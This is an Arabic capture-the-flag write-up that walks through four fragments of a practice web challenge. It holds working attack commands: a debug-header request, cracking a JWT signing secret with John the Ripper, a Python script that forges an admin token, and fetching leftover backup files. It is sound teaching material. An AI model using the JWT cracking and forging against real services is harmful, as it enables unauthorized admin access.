# The Dark Web — CTF Writeup

بقلم: حل تفصيلي خطوة بخطوة

## نظرة عامة على التحدي

التحدي قائم على فكرة أن الـ **Master Key** مقسّم إلى 4 أجزاء (Fragments)، كل جزء مخبّأ في ثغرة أو خلل أمني مختلف داخل تطبيق الويب الهدف:

| الجزء | مكان الاختباء |
|---|---|
| Fragment 1 | تسريب معلومات عبر Debug Mode |
| Fragment 2 | Cookie متنكرة في شكل Tracking Data |
| Fragment 3 | بيانات إدارية مكشوفة عبر Admin API |
| Fragment 4 | ملفات نسخ احتياطية قديمة منسية على السيرفر |

صيغة العلم النهائي:

```
CyberHx{fragment1_fragment2_fragment3_fragment4}
```

الهدف: `https://shadowarms-ctf-ruby.vercel.app`

---

## الخطوة 0: تجهيز بيئة العمل في Kali

```bash
mkdir -p ~/ShadowArms
cd ~/ShadowArms
```

**شرح الأمر:**
- `mkdir`: إنشاء مجلد جديد.
- `-p`: ينشئ كل المجلدات الوسيطة في المسار لو مش موجودة، وما يرميش خطأ لو المجلد موجود أصلًا.
- `cd`: الدخول إلى المجلد.

بعدها نخزن رابط الهدف في متغير بيئي لتسهيل كتابة الأوامر لاحقًا:

```bash
TARGET="https://shadowarms-ctf-ruby.vercel.app"
```

ونتأكد إن الموقع شغّال:

```bash
curl -I "$TARGET"
```

- `curl`: أداة لإرسال طلبات HTTP من الطرفية.
- `-I`: يطلب الـ Headers فقط (HEAD request) من غير تحميل محتوى الصفحة، وده كافي للتأكد إن السيرفر شغّال ويرد.

---

## Fragment 1 — تسريب عبر Debug Mode

### فكرة الجزء
بعض التطبيقات بتسيب "وضع التصحيح" (Debug Mode) شغّال في بيئة الإنتاج عن طريق الخطأ. هذا الوضع مخصص أصلًا لمساعدة المطورين على تتبع الأخطاء، لكنه لو ترك مفعّلًا يكشف معلومات حساسة زي:
- أسماء متغيرات داخلية.
- إعدادات السيرفر.
- مراجع التخزين المؤقت (Cache references).
- معلومات عن بنية النظام.

### كيف عرفنا إن الجزء هنا؟
التلميح الخاص بالتحدي أشار صراحة إلى أن "بعض الموظفين تركوا Debug Mode مفعّلًا". هذا يوجّه مباشرة لفحص أي Endpoint متعلق بحالة النظام (status/health check)، لأن هذه النقاط غالبًا ما تكون أول مكان يُفعَّل فيه الـ Debug.

### الأمر
```bash
curl -s \
 -H "X-Debug-Token: shadownet" \
 "$TARGET/api/status?debug=true"
```

**شرح كل جزء من الأمر:**

| الجزء | وظيفته |
|---|---|
| `curl` | إرسال طلب HTTP |
| `-s` | وضع صامت (Silent) — يخفي شريط التقدم وتفاصيل الاتصال غير المهمة |
| `-H "X-Debug-Token: shadownet"` | إضافة Header مخصص يفعّل صلاحية الوصول لمعلومات Debug — تم تخمينه/اكتشافه كجزء من التحدي |
| `?debug=true` | معامل في الرابط يطلب من الخادم تفعيل عرض بيانات التصحيح الإضافية في الرد |

![تنفيذ طلب curl بالـ X-Debug-Token على /api/status والحصول على بيانات الـ debug الداخلية بصيغة JSON](images/01-fragment1-debug-curl.jpg)

### النتيجة واستخراج الـ Fragment
في رد الـ API ظهر حقل:
```json
"cache_ref": "aW50ZXJuYWxfNjJkMw=="
```
القيمة دي بصيغة **Base64** (يمكن ملاحظة ذلك من انتهائها بعلامة `==` وهي سمة مميزة لترميز Base64).

فك الترميز:
```bash
echo "aW50ZXJuYWxfNjJkMw==" | base64 -d
```
الناتج:
```
internal_62d3
```

**كيف عرفنا إن الناتج يحتوي على جزء العلم فعلًا؟** النص `internal_` هو مجرد وصف/بادئة توضيحية للقيمة، بينما اللاحقة `62d3` هي القيمة الفعلية المميزة (hex-like، 4 خانات) التي تتناسب مع صيغة أجزاء العلم في التحدي.

> **Fragment 1 = `62d3`**

---

## Fragment 2 — Session Cookies المتنكرة

### فكرة الجزء
التلميح يقول: *"The session cookies are dressed up as tracking data"* — يعني الموقع يستخدم كوكي شكلها الظاهري يوحي بأنها مجرد كوكي تتبّع (Tracking)، لكن محتواها الحقيقي مرتبط بجلسة المستخدم (Session).

الكوكيز (Cookies) هي بيانات صغيرة يخزنها المتصفح ويرسلها تلقائيًا مع كل طلب للسيرفر، وتُستخدم غالبًا لتتبع حالة الجلسة أو تفضيلات المستخدم.

### كيف عرفنا إن الجزء هنا؟
التلميح يوجّه مباشرة إلى فحص الكوكيز بدل أي مكان آخر، وتحديدًا كوكي تبدو بريئة الاسم لكنها تحمل بيانات الجلسة الحقيقية.

### خطوات الوصول
1. افتح الموقع في المتصفح.
2. اضغط `F12` لفتح أدوات المطور.
3. من تبويب **Application**، اختر **Cookies** من القائمة الجانبية.
4. اختر نطاق الموقع (Domain).
5. ابحث عن كوكي باسم مشبوه يشبه كوكيز التتبع: `_cfuid`.

![تبويب Application في DevTools يعرض كوكيز الموقع، ومنها كوكي _cfuid المتنكرة بقيمتها التي تبدو Hex](images/02-fragment2-cookie-devtools.jpg)

### القيمة والاستخراج
القيمة الموجودة:
```
6332567a633139694d444d31
```
هذه القيمة تتكوّن من أحرف `0-9a-f` فقط، وهو ما يدل على أنها **Hexadecimal**. يتطلب فك الترميز على مرحلتين متتاليتين.

**المرحلة 1 — Hex Decode:**
```bash
echo -n '6332567a633139694d444d31' | xxd -r -p
```
الناتج:
```
c2Vzc19iMDM1
```

**شرح الأداة:**
- `xxd`: أداة تحويل بين الصيغة الثنائية و Hex والعكس.
- `-r`: Reverse — تحويل من Hex إلى البيانات الأصلية (بدل العكس الافتراضي).
- `-p`: صيغة "plain" — تتعامل مع نص Hex متصل من دون أعمدة أو تنسيقات إضافية.

**المرحلة 2 — Base64 Decode:** الناتج من المرحلة الأولى (`c2Vzc19iMDM1`) شكله يوحي بـ Base64 (أحرف وأرقام منتظمة بدون رموز خاصة)، فنفك ترميزه:
```bash
echo -n 'c2Vzc19iMDM1' | base64 -d
```
الناتج النهائي:
```
sess_b035
```

> **Fragment 2 = `b035`** (نفس منطق Fragment 1: `sess_` بادئة وصفية، و`b035` هي القيمة الفعلية)

---

## Fragment 3 — Admin API و JWT

### فكرة الجزء
هذا الجزء متعلق بصلاحيات الإدارة (Admin Privileges). مفهوم أساسي هنا هو **JWT (JSON Web Token)**: توكن يُستخدم لنقل بيانات مرتبطة بهوية المستخدم وصلاحياته بين العميل والسيرفر، وبعض الأنظمة تتحقق من توقيع هذا التوكن قبل قبول البيانات المشفّرة بداخله — وإذا كان التحقق ضعيفًا أو قابلًا للتلاعب، يمكن انتحال صلاحيات أعلى (مثل صلاحية Admin).

### الخطوة 1 — افتح الموقع وفعّل تسجيل الشبكة (Network)

افتح الموقع في المتصفح: [ShadowArms Market](https://shadowarms-ctf-ruby.vercel.app)

بعدها:
1. اضغط `F12` لفتح أدوات المطور.
2. افتح تبويب **Network**.
3. فعّل خيار **Preserve log** (عشان الطلبات ما تتمسحش لما تنتقل بين الصفحات).
4. اعمل **Refresh** للصفحة.

### الخطوة 2 — ابحث عن طلب يحتوي على JWT

من تبويب Network:
1. اختار فلتر **Fetch/XHR**.
2. راقب الطلبات اللي ظهرت.
3. افتح الطلبات المتعلقة بـ `login` أو `auth` أو `session` أو `api`.
4. افتح تبويب **Headers** وابحث عن أي من:
   - `Authorization`
   - `auth_token`
   - `Bearer`
   - `Set-Cookie`
5. افتح تبويب **Response** وشوف هل السيرفر رجّع Token.

![تبويب Network في DevTools يعرض رد طلب init-session وبداخله auth_token بصيغة JWT](images/03-fragment3-network-jwt.jpg)

### الخطوة 3 — التعرف على شكل الـ JWT

لو لقيت توكن بالشكل ده:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.
eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiYnV5ZXIifQ.
SIGNATURE
```

يبقى ده **JWT**. علامته المميزة إنه مكوّن من 3 أجزاء مفصولة بنقطتين `.`:
- **Header** (أول جزء): يحدد الخوارزمية ونوع التوكن.
- **Payload** (الجزء الأوسط): يحمل بيانات المستخدم (زي `user` و`role`).
- **Signature** (الجزء الأخير): توقيع يتحقق من سلامة التوكن.

### كسر مفتاح توقيع الـ JWT باستخدام John the Ripper

بما إن التوكن موقّع بخوارزمية HMAC-SHA256، ممكن نحاول كسر المفتاح السري (Secret Key) المستخدم في التوقيع عن طريق هجوم قائمة كلمات (Wordlist Attack).

**1. احفظ التوكن في ملف نصي:**
```bash
echo "<التوكن الكامل>" > jwt.txt
```

**2. فك ضغط قائمة rockyou.txt إن لم تكن مفكوكة:**
```bash
sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz 2>/dev/null
```

**3. ابدأ الكسر بـ john:**
```bash
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
```

شرح الأمر:
- `john`: أداة John the Ripper لكسر كلمات المرور/المفاتيح.
- `--wordlist=...`: يحدد قائمة الكلمات المستخدمة في المحاولة.
- `--format=HMAC-SHA256`: يحدد نوع التوقيع المطلوب كسره (نفس خوارزمية توقيع الـ JWT).

![الطرفية أثناء تشغيل John the Ripper على التوكن المحفوظ، وكسر مفتاح HMAC-SHA256 وظهور shadow2003](images/04-fragment3-john-cracking.jpg)

النتيجة: john وجد المفتاح السري خلال ثوانٍ:
```
shadow2003
```

### توليد توكن Admin صالح وطلب /api/admin

بعد معرفة المفتاح السري، نقدر نصنع توكن جديد موقّع بنفس المفتاح، لكن ببيانات صلاحية Admin:

```bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:$PATH"
ADMIN_TOKEN=$(/usr/bin/python3 -c "
import base64, json, hmac, hashlib, time

def b64u(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

hdr = {'alg': 'HS256', 'typ': 'JWT'}
pay = {'user': 'admin', 'role': 'admin', 'level': 5, 'iat': int(time.time()), 'exp': int(time.time()) + 86400}
h = b64u(json.dumps(hdr, separators=(',', ':')))
p = b64u(json.dumps(pay, separators=(',', ':')))
msg = f'{h}.{p}'.encode()
sig = hmac.new(b'shadow2003', msg, hashlib.sha256).digest()
print(f'{h}.{p}.{b64u(sig)}')
")

curl -s -i -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://shadowarms-ctf-ruby.vercel.app/api/admin
```

شرح الأمر:
- `b64u`: دالة لتحويل البيانات إلى Base64 بصيغة URL-safe بدون علامات `=` (نفس ترميز JWT القياسي).
- `hdr` و `pay`: Header وPayload الجديدين، بصلاحية `role: admin` و `level: 5`.
- `hmac.new(b'shadow2003', msg, hashlib.sha256)`: توقيع الرسالة بنفس المفتاح السري اللي تم كسره.
- الناتج: توكن JWT صالح وموقّع بشكل صحيح، رغم إنه مُصنّع يدويًا بدل ما يكون صادر فعليًا من السيرفر.

![الطرفية أثناء بناء توكن Admin المُزوّر بلغة بايثون وإرساله إلى /api/admin](images/05-fragment3-forge-admin-token.jpg)

عند إرسال هذا التوكن إلى `/api/admin`، كان الرد:

```
HTTP/2 200
...
{"panel":"admin","access":"granted","users_online":47,"total_orders":8923,"revenue_btc":13372.5,"_system":{"version":"2.0.3-internal","master_key":"30653237","last_audit":"2003-10-28","db_status":"healthy"}}
```

![رد /api/admin الكامل بالـ Headers و الـ JSON، موضّح فيه access: granted وحقل master_key](images/06-fragment3-admin-response.jpg)

وهنا ظهرت نفس القيمة `master_key: 30653237` اللي نفكها إلى `0e27` زي في الخطوة التالية.

### الاستخراج
القيمة `30653237` تتكون من أحرف hex فقط، فهي Hexadecimal:
```bash
echo -n '30653237' | xxd -r -p
```
الناتج:
```
0e27
```

> **Fragment 3 = `0e27`**

### الدرس المستفاد من هذا الجزء
- الـ API قد يكشف بيانات غير ظاهرة في واجهة الموقع (UI).
- صلاحيات المستخدم مرتبطة بآليتي **Authentication** (التحقق من الهوية) و **Authorization** (التحقق من الصلاحية).
- أهمية التفريق بين بيانات الـ JWT نفسها وتوقيعه (Signature) عند تحليل أمانه.
- التعامل مع القيم المرمّزة بـ Hex.

---

## Fragment 4 — النسخ الاحتياطية القديمة (Old Backups)

### فكرة الجزء
التلميح: *"Old backups haven't been deleted"* — أي أن هناك ملفات نسخ احتياطية قديمة ما زالت متاحة على السيرفر. هذا من الأخطاء الأمنية الشائعة جدًا، لأن ملفات الباكأب قد تحتوي:
- بيانات مستخدمين كاملة.
- إعدادات النظام الداخلية.
- نسخ من قواعد البيانات.
- معلومات حساسة لم يُقصد نشرها للعامة.

### كيف عرفنا إن الجزء هنا؟
التلميح الإضافي في التحدي حدد مسارين مباشرين للتخمين/الفحص:
```
/backup/db.sql.bak
/.old/export.csv
```

### الخطوة 1: الوصول لملف الـ SQL Backup
```bash
curl -s \
 -H "Authorization: Bearer YOUR_ADMIN_TOKEN" \
 -H "X-Debug-Token: shadownet" \
 "$TARGET/backup/db.sql.bak"
```
(استبدل `YOUR_ADMIN_TOKEN` بالتوكن الذي تم الحصول عليه من خطوة Fragment 3)

هذا الملف هو نسخة SQL Dump من قاعدة البيانات، وبداخله تعليق مهم وجّهنا للخطوة التالية:
```sql
-- NOTE: Full order history exported to /.old/export.csv
-- NOTE: Archive contains 8923 records
-- WARNING: Contains PII - handle with care
```

### الخطوة 2: الوصول لملف الـ CSV
```bash
curl -s \
 -H "Authorization: Bearer YOUR_ADMIN_TOKEN" \
 -H "X-Debug-Token: shadownet" \
 "$TARGET/.old/export.csv"
```

![ناتج طلب /.old/export.csv في الطرفية، ويظهر فيه سجلات الطلبات ومن ضمنها سجل ORD-00007 بقيمة shipping_hash الخاصة به](images/07-fragment4-backup-csv.jpg)

أعمدة الملف:
```
order_id,user_id,product_id,amount_btc,status,shipping_hash,date
```

العمود المهم هنا هو `shipping_hash`. بفحص السجلات، وُجد سجل مميز:
```
ORD-00007
```
بقيمة `shipping_hash`:
```
35326230
```

### الاستخراج
القيمة Hexadecimal أيضًا:
```bash
echo -n '35326230' | xxd -r -p
```
الناتج:
```
52b0
```

> **Fragment 4 = `52b0`**

### ملاحظة مهمة حول هذا الجزء
ملف الـ SQL كان يحتوي أيضًا على قيمة `admin_hash`، لكن مجرد وجود Hash داخل نسخة احتياطية **لا يعني تلقائيًا** أنه جزء من الـ Master Key. يجب الاعتماد على السياق (التلميحات، التعليقات داخل الملفات، الأعمدة ذات الصلة المباشرة بموضوع التحدي) لتحديد القيمة الصحيحة — وهنا كانت `shipping_hash` الخاصة بالسجل المميز `ORD-00007` هي المقصودة فعلًا.

---

## تجميع الأجزاء الأربعة والعلم النهائي

| الجزء | المصدر | القيمة المستخرجة |
|---|---|---|
| Fragment 1 | Debug API (`cache_ref`) | `62d3` |
| Fragment 2 | Session Cookie (`_cfuid`) | `b035` |
| Fragment 3 | Admin API (`master_key`) | `0e27` |
| Fragment 4 | Backup CSV (`shipping_hash`) | `52b0` |

بتطبيق الصيغة المعطاة في وصف التحدي:
```
CyberHx{fragment1_fragment2_fragment3_fragment4}
```

**العلم النهائي:**
```
CyberHx{62d3_b035_0e27_52b0}
```

---

## ملخص المهارات المستخدمة في هذا التحدي

1. **اكتشاف معلومات عبر Headers مخصصة** وتفعيل أوضاع Debug.
2. **تحليل الكوكيز** والتمييز بين الكوكيز الوظيفية الحقيقية وتلك المموَّهة كبيانات تتبع.
3. **فحص واجهات API الإدارية**، وكسر مفتاح توقيع JWT، وتزوير توكن بصلاحيات مرتفعة.
4. **اكتشاف ملفات ونسخ احتياطية منسية** (مسارات شائعة مثل `/backup/`، `/.old/`).
5. **فك ترميز متعدد الطبقات**: Base64 و Hexadecimal، والتمييز بين الصيغتين من شكل النص.
